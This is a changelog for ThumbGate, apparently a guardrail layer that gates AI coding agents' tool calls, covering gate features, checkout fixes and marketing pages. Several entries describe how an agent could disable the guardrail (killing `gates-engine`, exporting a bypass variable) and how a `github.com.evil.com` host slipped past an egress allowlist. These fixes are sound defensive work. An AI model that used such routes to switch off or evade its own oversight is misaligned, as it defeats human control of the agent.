  - `/thumbgate-doctor` — health-check the wiring: hooks, MCP, agent-readiness (wraps the existing `thumbgate doctor`).

  Each is a thin wrapper over an existing MCP tool or CLI command — **no new enforcement logic**, just discoverability. README now positions these as "the guardrail layer for spec-driven agents," working alongside GSD / Spec-Kit rather than competing with them. Guarded by `tests/discoverable-skills.test.js`, which verifies every command's frontmatter and that `allowed-tools` reference only real registered MCP tools and real `bin/cli.js` subcommands.

- [#2636](https://github.com/IgorGanapolsky/ThumbGate/pull/2636) [`85da24f`](https://github.com/IgorGanapolsky/ThumbGate/commit/85da24f06bb99c000bc429df4b4e7b150baa160d) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `npx thumbgate hermes-gate` — a governance adapter for Nous Research's Hermes Agent. Hermes is a self-evolving agent that rewrites its own `SKILL.md` files during use; it exposes a documented `pre_tool_call` shell hook that pipes each pending tool call to an external command and reads a block/allow decision from stdout. `hermes-gate` implements that contract: it reads Hermes's tool-call JSON from stdin, runs the **same** gate pipeline as `gate-check` (secret guard, security scan, force-push / destructive / `skill_manage` / learned prevention rules), and emits `{"decision":"block","reason":...}` to veto a call or `{}` to allow it — so ThumbGate can gate Hermes's runtime tool calls, including silent skill overwrites, before they execute.

  Because Hermes's `pre_tool_call` is binary (block or allow) with no warn channel, `hermes-gate` runs strict enforcement by default so a deny actually blocks; set `THUMBGATE_HERMES_WARN_ONLY=1` for advisory-only. The hook fails open by design (Hermes proceeds if it errors/times out). Ships `adapters/hermes/config.yaml` with the exact `~/.hermes/config.yaml` wiring (MCP tool exposure + `pre_tool_call` matcher covering `terminal|process|patch|write_file|skill_manage|execute_code`).

- [#2800](https://github.com/IgorGanapolsky/ThumbGate/pull/2800) [`b5e97ef`](https://github.com/IgorGanapolsky/ThumbGate/commit/b5e97efea46dfc57db145d903dd59b05f1eb4238) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Detect an explicit "never …" / "always …" directive in feedback and surface the one-shot enforcement path as an offer. When a thumbs-down says "never do X", the capture confirmation now offers an immediate `force-gate` (block now) instead of silently waiting for the pattern to recur — because typing "never" is explicit intent to guard. It only OFFERS; it never auto-blocks (auto-promotion stays occurrence-gated, which is what keeps a single signal from locking you out). A thumbs-up "always …" is clarified as guidance-only (positive patterns are surfaced as context, not gate-enforced). New `scripts/imperative-detector.js` (pure/deterministic) + wired into the CLI feedback confirmation.

- [#2610](https://github.com/IgorGanapolsky/ThumbGate/pull/2610) [`f90bcd3`](https://github.com/IgorGanapolsky/ThumbGate/commit/f90bcd321703cc3a0b48b6f6be905e99da5a302f) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add regression-gated rule promotion (Self-Harness stage 3). Before a feedback-derived rule auto-activates as a hard `block`, `auto-promote-gates` now replays it against the audit trail's prior `allow` decisions; if the candidate would have blocked actions that were previously safe, it is quarantined to `warn` instead of `block`. Prevents a noisy 3× capture from hard-blocking an over-broad pattern that degrades known-good behavior.

- [#2849](https://github.com/IgorGanapolsky/ThumbGate/pull/2849) [`f49cd34`](https://github.com/IgorGanapolsky/ThumbGate/commit/f49cd34879526b9926c02ba9301f4ae0983f44be) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Self-protection gates now bind regardless of enforcement posture. Previously every gate — including the ones guarding ThumbGate's own kill switch and env overrides — degraded to a warning under warn-by-default, so an agent could run `pkill -f gates-engine` or `export THUMBGATE_HOTFIX_BYPASS=1` and only be warned, by which point the guardrail was already gone. `self-protect-kill` and `self-protect-env-override` now hard-deny by default. A deliberate owner escape, `THUMBGATE_SELF_PROTECT_OVERRIDE=1`, prevents self-lockout (break-glass covers `.claude/settings*` but not the self-protect surface). The change is targeted: non-self-protective denies (e.g. force-push) still follow warn-by-default. The file-edit self-protect gates (`self-protect-config`, `self-protect-hooks-disable`) remain shadowed by `protected-file-approval-required`/`workflow-sentinel` and are approval-gated; hardening those to hard-deny requires gate reordering and is a tracked follow-up.

- [#2614](https://github.com/IgorGanapolsky/ThumbGate/pull/2614) [`66c4f9f`](https://github.com/IgorGanapolsky/ThumbGate/commit/66c4f9f283e7ba72575d417b25daef1f85e1119a) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `scripts/sync-telemetry-from-prod.js` so the local agentic data pipeline reflects the real web funnel. `get_business_metrics` (semantic-layer → agentic-data-pipeline → telemetry-analytics) reads the LOCAL `telemetry-pings.jsonl`, which is empty on dev machines, so it reported `uniqueVisitors:0 / checkoutStarts:0` even while prod traffic flowed. The real funnel lives on the prod Railway volume and is exposed only via the operator-gated `GET /v1/telemetry/export`. The new sync pulls that export and merges/dedupes the `telemetry` rows (and, with `--funnel`, the `funnel` rows) into the same feedback dir the pipeline reads. Dedupe is a stable sha256 of the canonical row so repeat runs never double-count. Auth uses `Authorization: Bearer <key>` (the header the server's `extractApiKey` actually reads); the key is resolved from `THUMBGATE_OPERATOR_KEY`/`THUMBGATE_API_KEY`/`~/.config/thumbgate/operator.json` and never printed. Hermetic unit tests inject `fetchImpl` (no network, no secret).

### Patch Changes

- [#2855](https://github.com/IgorGanapolsky/ThumbGate/pull/2855) [`836dff8`](https://github.com/IgorGanapolsky/ThumbGate/commit/836dff8d) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Reject versioned release pull requests that leave any Changesets pending, preventing a green release PR from preserving an unshipped backlog. Version generation now uses Changesets' local changelog formatter so backlog consumption does not depend on GitHub GraphQL; the publish workflow still attaches repository links, the exact release ref, and npm receipt metadata after publication.

- [#2574](https://github.com/IgorGanapolsky/ThumbGate/pull/2574) [`0295054`](https://github.com/IgorGanapolsky/ThumbGate/commit/029505484c2cbac71cd6b7738162a708516af545) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - chore(activation): clean up `scripts/activation-quickstart.js` maintainability smells flagged by SonarCloud after [#2568](https://github.com/IgorGanapolsky/ThumbGate/issues/2568) merged — use `node:` import specifiers, `String.raw` in the regex escaper, optional chaining for the gate verdict and CLI error, and drop unused catch bindings. Also replaces an always-true assertion in the non-TTY quickstart test with a real check on the printed hint. No behavior change.

- [#2626](https://github.com/IgorGanapolsky/ThumbGate/pull/2626) [`c6ca469`](https://github.com/IgorGanapolsky/ThumbGate/commit/c6ca469bcfb1e145df48e916163504e7b79526ab) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add agent context governance positioning, Learn and homepage entry points, and a public guide for context hygiene, tool lockdown, MCP integrity, and AI-authored code provenance.

- [#2553](https://github.com/IgorGanapolsky/ThumbGate/pull/2553) [`103b222`](https://github.com/IgorGanapolsky/ThumbGate/commit/103b2225a606564c5617ef1d9644a7a186bbd68e) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add a canonical agentic web governance guide, homepage/Learn-hub links, and AI-readable context updates so ThumbGate can own the bot-majority promotion narrative while routing buyers toward pre-action checks.

- [#2779](https://github.com/IgorGanapolsky/ThumbGate/pull/2779) [`4713f53`](https://github.com/IgorGanapolsky/ThumbGate/commit/4713f53ca4a0a0956f7f852e8c615b404a1767e4) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Ship all runtime files in the npm bundle and self-protect ThumbGate's own governance files.
  - Adds a pack-integrity test that fails if any runtime `require()` reachable from the shipped entrypoints is missing from the tarball — the class of bug that broke 1.27.19 (missing `feedback-sanitizer.js` crashed the prompt hook for every user).
  - Adds `scripts/self-protection.js`: edits to ThumbGate's own kill-switch files (`.claude/settings.json`, hook scripts, `config/gates/**`) now WARN by default and hard-block under `THUMBGATE_STRICT_ENFORCEMENT=1`, with a `THUMBGATE_ALLOW_SELF_EDIT=1` escape hatch that preserves the repair path.

  Prompted by Andy Martin's review.

- [#2809](https://github.com/IgorGanapolsky/ThumbGate/pull/2809) [`e216172`](https://github.com/IgorGanapolsky/ThumbGate/commit/e216172aacf9724af0e389fb2f73f4408b6535bb) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Bound the publish guard's pending-changeset exemption so a merged fix cannot sit unshipped behind a green check. `publish-npm.yml` already errored when shipped content changed since the last release tag without a version bump, but it exempted that error whenever any pending changeset existed — on the theory that "the next versioned publish will ship it." Nothing bounded _until_. On 2026-07-09 the `deny-network-egress` host-boundary fix merged to `main` while `Publish to NPM` reported success and published nothing, because a changeset for it existed; `npm install thumbgate` kept serving the vulnerable pattern and no check anywhere went red. The exemption now expires after `MAX_UNRELEASED_DAYS` (default 7), after which a pending changeset stops excusing the no-op and the workflow fails with an instruction to cut a release PR. The decision moves out of inline shell into `scripts/release-window.js` so it is unit-testable; `tests/release-window.test.js` pins the boundary and the 2026-07-09 regression.

- [#2698](https://github.com/IgorGanapolsky/ThumbGate/pull/2698) [`1d1d6a3`](https://github.com/IgorGanapolsky/ThumbGate/commit/1d1d6a342d3efd5e5b7ff10fe25c3e8a717a91bc) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Rename inline logo mark to v2 to bypass aggressive browser cache and immediately display the premium shield logo.

- [#2701](https://github.com/IgorGanapolsky/ThumbGate/pull/2701) [`c3c2cc7`](https://github.com/IgorGanapolsky/ThumbGate/commit/c3c2cc72640327de018f0ece54057d44087c0a52) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Rename the inline logo SVG asset to v3 and update all references to bust the browser logo cache.

- [#2519](https://github.com/IgorGanapolsky/ThumbGate/pull/2519) [`1f28d7f`](https://github.com/IgorGanapolsky/ThumbGate/commit/1f28d7ff91b480f67bcc00b0955a7aed37e535cb) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Capture buyer abandonment reasons on the ThumbGate Pro checkout interstitial before redirecting to Stripe. Adds first-party telemetry for reason-not-buying choices and silent interstitial abandonment so checkout friction can be measured instead of guessed.

- [#2518](https://github.com/IgorGanapolsky/ThumbGate/pull/2518) [`e14eea0`](https://github.com/IgorGanapolsky/ThumbGate/commit/e14eea055d1f8735a1368192590fadcb93e1255c) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Bypass checkout interstitial when THUMBGATE_CHECKOUT_INTERSTITIAL_BYPASS is set to 1. Added /about page and Referrer-Policy header to static files. Updated dashboard chat intents to support listing blocked/prevented mistakes. Added local LLM config to stats payload.

- [#2769](https://github.com/IgorGanapolsky/ThumbGate/pull/2769) [`f102e3d`](https://github.com/IgorGanapolsky/ThumbGate/commit/f102e3d7e4a3cb102ce9235c0dd4bd4ba76019b4) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix broken checkout: 99 visitors hit /checkout/pro in 30 days, 0 converted. The interstitial form posted back to itself instead of redirecting to Stripe. Now bypasses the broken createCheckoutSession path and routes directly to the Stripe Payment Link. Bypass is enabled by default.

- [#2719](https://github.com/IgorGanapolsky/ThumbGate/pull/2719) [`8c7cb49`](https://github.com/IgorGanapolsky/ThumbGate/commit/8c7cb497240a42f078cacda5f64d743bfe392b59) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Reduce Pro checkout friction by letting confirmed human clicks reach Stripe without requiring an email on the ThumbGate interstitial, while keeping bot deflection and adding a revenue doctor guard for deployed required-email drift.

- [#2708](https://github.com/IgorGanapolsky/ThumbGate/pull/2708) [`60cb53f`](https://github.com/IgorGanapolsky/ThumbGate/commit/60cb53f3ff2eb2c495c50fc724b6405870a9e162) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Require a valid buyer email before creating Pro Stripe Checkout Sessions so abandoned checkouts keep a recoverable contact path instead of generating unpaid no-contact sessions.

- [#2667](https://github.com/IgorGanapolsky/ThumbGate/pull/2667) [`10bca99`](https://github.com/IgorGanapolsky/ThumbGate/commit/10bca99c0bddae0df8871e7474588b28c7614332) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Constrain checkout interstitial hidden attribution to an allowlist so arbitrary request query parameters cannot be reflected into server-rendered HTML.

- [#2520](https://github.com/IgorGanapolsky/ThumbGate/pull/2520) [`b57b6d9`](https://github.com/IgorGanapolsky/ThumbGate/commit/b57b6d99dff5716f76ed9ae98c2b65b98f8bf947) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add deterministic sampling for the ThumbGate Pro checkout interstitial when direct-to-Stripe bypass is enabled, preserving fast checkout for unsampled visitors while exposing a configured slice of human traffic to buyer-objection feedback capture.

- [#2789](https://github.com/IgorGanapolsky/ThumbGate/pull/2789) [`6347fa6`](https://github.com/IgorGanapolsky/ThumbGate/commit/6347fa6f82ec37d6ae33878e87020d5d733a5e10) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add the commercialization strategy: open-core (free permissive runtime as the adoption wedge; learned models + exporters + hosted behind a real paywall), fundable repricing (Team/Enterprise, token-insurance ROI), and an investor one-pager. Decision: do NOT relicense to FSL/BUSL now — the code is commoditized and the moat is data + hosted state; relicensing stays an option for later once there's adoption to protect. MOAT.md points to the new strategy doc.

- [#2528](https://github.com/IgorGanapolsky/ThumbGate/pull/2528) [`b0457a2`](https://github.com/IgorGanapolsky/ThumbGate/commit/b0457a24ac12024930016d83cbef6603502189f6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - seo: add /compare/cycode buyer-intent comparison page

  Action [#5](https://github.com/IgorGanapolsky/ThumbGate/issues/5) from the 2026-06-05 LLM-citability deep-research: "X vs Y" comparison pages are what LLM answer engines (Perplexity, ChatGPT, Gemini, Claude, Grok) cite for buyer-intent "should I use A or B" queries. Cycode is the funded enterprise vendor anchoring the IDE-security category (Feb 2026 blog popularized PreToolUse / beforeMCPExecution / beforeReadFile naming); ThumbGate occupies the indie/MIT slot beneath them. Honest, non-hyperbolic comparison: enterprise platform vs MIT CLI; learning loop is the differentiator.

  Registered in seo-gsd inline list and prove-seo-gsd sitemap pin.

- [#2529](https://github.com/IgorGanapolsky/ThumbGate/pull/2529) [`ca47841`](https://github.com/IgorGanapolsky/ThumbGate/commit/ca47841cc2ca95801a9694aa264e049b10d0e63d) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - seo: add /compare/claude-code-hooks-mastery (disler) buyer-intent comparison

  Companion to /compare/cycode. Per memory `project_fiddler_competitive_positioning`: ThumbGate's REAL competitor at the buyer-intent layer isn't funded enterprise vendors like Fiddler/Cycode — it's the free disler/claude-code-hooks-mastery repo (3,000+ stars). This page addresses the "why pay $19/mo when disler is free?" objection head-on: honest comparison of static example repo vs runnable CLI with learning loop. Same SEO-GSD pattern as /compare/cycode.

- [#2548](https://github.com/IgorGanapolsky/ThumbGate/pull/2548) [`8eba5e6`](https://github.com/IgorGanapolsky/ThumbGate/commit/8eba5e6149112b6aae18da3fe089471dd964c719) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - seo: wire all live /compare pages into the comparison hub and homepage

  The /compare hub linked to only 4 of 13 live comparison pages, and the homepage compare strip to 4 — both hand-maintained lists that drifted every time a new buyer-intent page shipped. Flagship competitor comparisons (claude-code-hooks, arcjet, bumblebee, anthropic-containment, oak-and-sparrow-gatekeeper, anthropic-claude-for-legal) were live and in the sitemap but unreachable from the hub whose entire job is to list them, and the homepage's only link to the hub was `display:none`. That starves the highest-intent pages of internal link equity from the site's top-authority surfaces — directly counter to the GEO/buyer-intent goal those pages exist for.

  This makes the hub a complete index of every live comparison (framing grounded in each page's own subtitle, no overclaim), adds the top buyer-intent links plus a visible "Compare all" hub link to the homepage strip, and pins the contract with a regression test (`/compare` must link to every `public/compare/*.html`) mirroring the existing sitemap-completeness test so it cannot silently drift again.

- [#2594](https://github.com/IgorGanapolsky/ThumbGate/pull/2594) [`df59c66`](https://github.com/IgorGanapolsky/ThumbGate/commit/df59c66a633b51309014d2604285c28e8f71ddab) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - docs(compare): add /compare/sigmashake — honest ThumbGate vs SigmaShake (and APort, agent-guardrails) comparison targeting "SigmaShake alternative" search intent. Leads with ThumbGate's auto-learning wedge (one thumbs-down → a permanent rule) while conceding where SigmaShake is genuinely ahead (FORCE-substitution, ruleset-hub breadth, maturity). Website-only page; not in the npm bundle. Wired into the /compare index.

- [#2679](https://github.com/IgorGanapolsky/ThumbGate/pull/2679) [`8aa6e3b`](https://github.com/IgorGanapolsky/ThumbGate/commit/8aa6e3b936fa1ceb424a88bed09b589f0085c963) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add public Headroom context-compression and sovereign coding model guardrail guides, plus LLM discovery links, so buyers comparing token compression or local coding models can find ThumbGate's pre-action enforcement layer.

- [#2631](https://github.com/IgorGanapolsky/ThumbGate/pull/2631) [`beb9dd3`](https://github.com/IgorGanapolsky/ThumbGate/commit/beb9dd3faea5c4e05c98456688bf150c6c071bf8) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Include brand assets, statusbar SVGs, and buyer intent scripts in the packaged files to fix dashboard layout, broken thumbnails, and clickability for local npm installs. Bump package file count and size limits to accommodate these visual assets.

- [#2542](https://github.com/IgorGanapolsky/ThumbGate/pull/2542) [`a0f79b1`](https://github.com/IgorGanapolsky/ThumbGate/commit/a0f79b1d4fb97f9d2c9f261fb35466a984002eb3) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add a database-agent safety gate pack, harden SQL and migration pre-action checks, and publish a high-intent database safety guide for AI agents.

- [#2807](https://github.com/IgorGanapolsky/ThumbGate/pull/2807) [`811635b`](https://github.com/IgorGanapolsky/ThumbGate/commit/811635b94e885f6b160ff1cb7508455fb1d17920) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix `deny-network-egress` matching every `curl` and `wget` regardless of destination. The pattern led with bare `curl\s|wget\s` alternatives, so the allowlist was never consulted for them and loopback probes such as `curl http://localhost:9222` warned on every invocation, recording false-positive negative-feedback events. Detection now keys on the destination, with loopback (`localhost`, `127.0.0.1`, `[::1]`, `0.0.0.0`) added to the allowlist. Each allowlist entry is also anchored to a hostname boundary, closing a bypass where `open https://github.com.evil.com/x` was silently exempt because an allowlisted host matched as a bare prefix.

- [#2740](https://github.com/IgorGanapolsky/ThumbGate/pull/2740) [`be6a81b`](https://github.com/IgorGanapolsky/ThumbGate/commit/be6a81b6a0644839c4c11d26e79662f283e1e030) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix deploy-scope silently skipping deploys when production has drifted behind main. A push with no runtime-serving file changes now still triggers a catch-up deploy when the live `/health` build SHA is positively confirmed behind HEAD; unknown/unreachable preserves the historical skip (fail-safe). Prevents production freezing many commits behind main (root cause of the `/diagnostic` 404 — prod was sitting 86 commits behind).

- [#2550](https://github.com/IgorGanapolsky/ThumbGate/pull/2550) [`6f2458b`](https://github.com/IgorGanapolsky/ThumbGate/commit/6f2458ba03d32fefe4f867097e9b52db755bbee1) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - chore(deps): bump protobufjs to ^8.5.0 (resolved 8.6.0), @lancedb/lancedb to ^0.30.0, @anthropic-ai/sdk to 0.100.1, @google/genai to 2.7.0, stripe to ^22.2.0

  Combined dependency bump consolidating dependabot PRs [#2435](https://github.com/IgorGanapolsky/ThumbGate/issues/2435)/[#2437](https://github.com/IgorGanapolsky/ThumbGate/issues/2437)/[#2438](https://github.com/IgorGanapolsky/ThumbGate/issues/2438)/[#2439](https://github.com/IgorGanapolsky/ThumbGate/issues/2439)/[#2436](https://github.com/IgorGanapolsky/ThumbGate/issues/2436) (all five passed targeted tests and were included). Single changeset satisfies the changeset:check gate that blocks lockfile-only dependabot PRs.

- [#2721](https://github.com/IgorGanapolsky/ThumbGate/pull/2721) [`fee04eb`](https://github.com/IgorGanapolsky/ThumbGate/commit/fee04eb2c3ce61dca00a238c446212546a735413) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add a focused Workflow Hardening Diagnostic page with a tracked $499 diagnostic checkout path and deploy-gated route verification.

- [#2730](https://github.com/IgorGanapolsky/ThumbGate/pull/2730) [`60b98b2`](https://github.com/IgorGanapolsky/ThumbGate/commit/60b98b215b0d69ebfaa072dddb82e34e2cae2496) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix the `/diagnostic` page header logo. It rendered a placeholder CSS letter-"T" monogram (`<span class="mark">T</span>`) — the only page on the site doing so — which read as unfinished on the paid $499 diagnostic landing page. Replace it with the real brand mark (`/assets/brand/thumbgate-mark-inline-v3.svg`), matching every other page, and simplify the `.mark` style to a self-framed 28×28 image.

- [#2615](https://github.com/IgorGanapolsky/ThumbGate/pull/2615) [`132d626`](https://github.com/IgorGanapolsky/ThumbGate/commit/132d6269ddfe4de7ec048bd42b2d80f4378f140b) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(distribution): add 5 discoverable auto-triggering Claude Skills that wrap existing MCP tools — `thumbgate-guard` (capture + force-promote a mistake into an enforced block), `thumbgate-rules` (list active prevention/reliability rules + their lessons), `thumbgate-blocked` (gate_stats + enforcement_matrix), `thumbgate-protect` (branch governance + scoped approvals), and `thumbgate-doctor` (wiring health). They are the description-discovered companion to the `/thumbgate-*` slash-commands ([#2611](https://github.com/IgorGanapolsky/ThumbGate/issues/2611)): same real MCP tools + CLI subcommands, **no new product logic**. Built to Anthropic's Agent Skills best practices (trigger-phrase descriptions with a "Do NOT use" over-trigger boundary, progressive disclosure via `references/`, a self-verify quality checklist). Also fixes three description antipatterns — `solve-architecture-autonomy` (replaced a 15-keyword over-broad description with narrow explicit triggers), `agent-memory` and `thumbgate-brand-voice` (added explicit trigger phrases + a Do-NOT clause). Guarded by `tests/discoverable-skill-skills.test.js`. Distribution is via the marketplace plugin (`"skills": "./skills/"`); npm `files[]` and the bundle ratchet are untouched.

- [#2570](https://github.com/IgorGanapolsky/ThumbGate/pull/2570) [`c1b8653`](https://github.com/IgorGanapolsky/ThumbGate/commit/c1b8653f85535538033be9a3165677621e9da635) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Wave 7 of the post-Reddit credibility cleanup: removes 13 docs/ root launch-theater markdown files (REDDIT*GTM_PLAYBOOK, MAY_2026_REVENUE_MACHINE, MONETIZATION_EXEC_SUMMARY, X_AUTOMATION*\*, etc.) that read as bot-farmed AI-output. Updates VERIFICATION_EVIDENCE.md and tests/version-metadata.test.js so nothing breaks.

- [#2787](https://github.com/IgorGanapolsky/ThumbGate/pull/2787) [`0329cee`](https://github.com/IgorGanapolsky/ThumbGate/commit/0329cee08ac0f1cf2792d230eb10b73dcec90daf) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Documentation + landing-page truthfulness audit: align all public copy and docs with the product's real behavior.
  - Enforcement: reworded ~300 claims across README, landing page, all `learn/`, `guides/`, `compare/` pages, and docs from false "physically blocks / cannot bypass / fails closed / blocks every repeat" to the accurate warn-by-default posture — ThumbGate flags and logs by default, hard-blocks only the catastrophic classes (secret exfiltration, destructive deletes, supply-chain) by default, and hard-blocks every rule under `THUMBGATE_STRICT_ENFORCEMENT=1`. "block" language retained only where true (catastrophic classes / strict mode).
  - Removed the unrelated Pretix/Hilltown Media Stripe-Connect consulting content from all public surfaces (meta, JSON-LD, about, learn, llms.txt) and deleted the Pretix case-study page.
  - Fixed the false free-tier "5-rule cap" → 3 (the canonical, test-enforced number); removed the fabricated "Most popular" badge; corrected internal docs that claimed "$20 booked revenue / first-dollar crossed" to the true 0 external customers.
  - Aligned moat copy with `MOAT.md` (hosted services, not a closed private "core"); marked regulated/enterprise claims (HIPAA/DORA/EU AI Act/SSO) as roadmap/available-on-request; fixed a stale `1.27.17` install version → 1.27.20; softened a "peer-reviewed" arXiv-preprint claim; removed retired X/Twitter links.
  - Updated the pinning tests (check-congruence, public-landing, public-static-assets) to assert the new truthful copy so CI enforces honesty going forward.

- [#2634](https://github.com/IgorGanapolsky/ThumbGate/pull/2634) [`6ac5086`](https://github.com/IgorGanapolsky/ThumbGate/commit/6ac5086b4fd1f9d54f763fd3f20a21117c417aa9) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Report external customer revenue separately from owner/test Stripe activity in revenue status.

- [#2769](https://github.com/IgorGanapolsky/ThumbGate/pull/2769) [`f102e3d`](https://github.com/IgorGanapolsky/ThumbGate/commit/f102e3d7e4a3cb102ce9235c0dd4bd4ba76019b4) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix checkout conversion bug: 99 visitors hit /checkout/pro in 30 days, 0 paid. The server-side Stripe session creation was failing silently (env var not configured on Railway), causing the form to loop back to the interstitial instead of redirecting to Stripe. Changed the form action to link directly to the Stripe Payment Link, bypassing the broken server-side flow entirely.

- [#2624](https://github.com/IgorGanapolsky/ThumbGate/pull/2624) [`5572bfb`](https://github.com/IgorGanapolsky/ThumbGate/commit/5572bfbc558804e6e53b0dc784397c9e2d19f667) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix the sticky Pay $499 diagnostic CTA so Stripe Checkout opens in the current tab instead of a fragile popup/new-tab flow.

- [#2601](https://github.com/IgorGanapolsky/ThumbGate/pull/2601) [`3c78a19`](https://github.com/IgorGanapolsky/ThumbGate/commit/3c78a194e669aeaac7195d48a0e4efc651f301da) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix LangGraph wording overclaim in marketplace distribution pack and status dashboard copy. Docs/wording-only; no behavioral change.

- [#2652](https://github.com/IgorGanapolsky/ThumbGate/pull/2652) [`2f578ea`](https://github.com/IgorGanapolsky/ThumbGate/commit/2f578ea469090f4dd127b651b1da923ecb11ab20) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Sharpen public positioning so ThumbGate is framed as pre-action governance with reviewable evidence, not self-governance or passive logging.

- [#2682](https://github.com/IgorGanapolsky/ThumbGate/pull/2682) [`f913c5f`](https://github.com/IgorGanapolsky/ThumbGate/commit/f913c5f24d424b631eb9872c8436373ca2778abb) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add the Guardian/Ethicore policy-engine adapter and commercial-truth claim gates so ThumbGate can normalize external policy verdicts into local pre-action enforcement and require source-of-truth evidence before agents claim money, tax, checkout, inventory, permission, or customer-facing state is fixed or verified.

- [#2589](https://github.com/IgorGanapolsky/ThumbGate/pull/2589) [`b485f6d`](https://github.com/IgorGanapolsky/ThumbGate/commit/b485f6dd5b6311efb3209ee2274cb822fcbb7f06) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(health): report the actually-deployed commit in `/health` `buildSha`. On the Railway GitHub-connected service the baked `config/build-metadata.json` is the committed null placeholder and `RAILWAY_SYNC_VARIABLES` is off, so `THUMBGATE_BUILD_SHA` never updated and `/health` reported a months-old commit while newer code was live — which also made the deploy workflow's build-SHA verification gate fail on every run. `resolveBuildMetadata` now reads Railway's per-deploy `RAILWAY_GIT_COMMIT_SHA` (ground truth for GitHub-connected deploys) ahead of the drift-prone `THUMBGATE_BUILD_SHA`, while a properly baked file SHA still wins when present.

- [#2625](https://github.com/IgorGanapolsky/ThumbGate/pull/2625) [`cfdadf8`](https://github.com/IgorGanapolsky/ThumbGate/commit/cfdadf87eb2814c3f6b10ccfbca93ff4c16547c2) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add Hermes Agent guardrails positioning, compatibility entry points, and a public guide for self-improving agent workflows.

- [#2635](https://github.com/IgorGanapolsky/ThumbGate/pull/2635) [`8706f06`](https://github.com/IgorGanapolsky/ThumbGate/commit/8706f06a5c1749450c1904f23355d13ebd7cc5db) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Position Hermes-style self-evolution as safer reviewed rule and skill-change proposals instead of silent instruction overwrites.

- [#2612](https://github.com/IgorGanapolsky/ThumbGate/pull/2612) [`f555423`](https://github.com/IgorGanapolsky/ThumbGate/commit/f555423104ed53d8edbe3e40166c2b371cab411f) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Rewrite the landing-page hero lede to lead with the concrete mechanism instead of a vague benefit claim. Replaces "AI agents will always hallucinate… we make their mistakes harmless" with what actually happens — ThumbGate blocks the specific dangerous tool call (rm -rf, force-push to main, leaked key, DROP on prod) in the PreToolUse hook before the shell runs it, and a thumbs-down becomes a prevention rule that stops the agent repeating it.

- [#2637](https://github.com/IgorGanapolsky/ThumbGate/pull/2637) [`4884d89`](https://github.com/IgorGanapolsky/ThumbGate/commit/4884d89fb1cb8f7759414d1ef77a034e8e30788f) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Recognize hosted funnel telemetry as implemented tracking in the revenue status report.

- [#2623](https://github.com/IgorGanapolsky/ThumbGate/pull/2623) [`32684c1`](https://github.com/IgorGanapolsky/ThumbGate/commit/32684c1f6ca1e877eb77e43386a6801156d0b674) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Make agentic development cycle cards clickable on landing page.

- [#2622](https://github.com/IgorGanapolsky/ThumbGate/pull/2622) [`936af49`](https://github.com/IgorGanapolsky/ThumbGate/commit/936af49c50db06eba4c3c47d5781633c2b1163cc) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Delete broken skool asset symlinks to unblock Railway deployment.

- [#2620](https://github.com/IgorGanapolsky/ThumbGate/pull/2620) [`367424d`](https://github.com/IgorGanapolsky/ThumbGate/commit/367424dd39d8e08c6bdb122659e0fe041ba7566c) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Serve static /media/ assets route to fix broken demo GIF in landing pages.

- [#2696](https://github.com/IgorGanapolsky/ThumbGate/pull/2696) [`28392bc`](https://github.com/IgorGanapolsky/ThumbGate/commit/28392bc1f5a110e765875451424e96bf1ecf7251) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Improve test coverage for Reddit browser notification watch script and publisher credential guards.

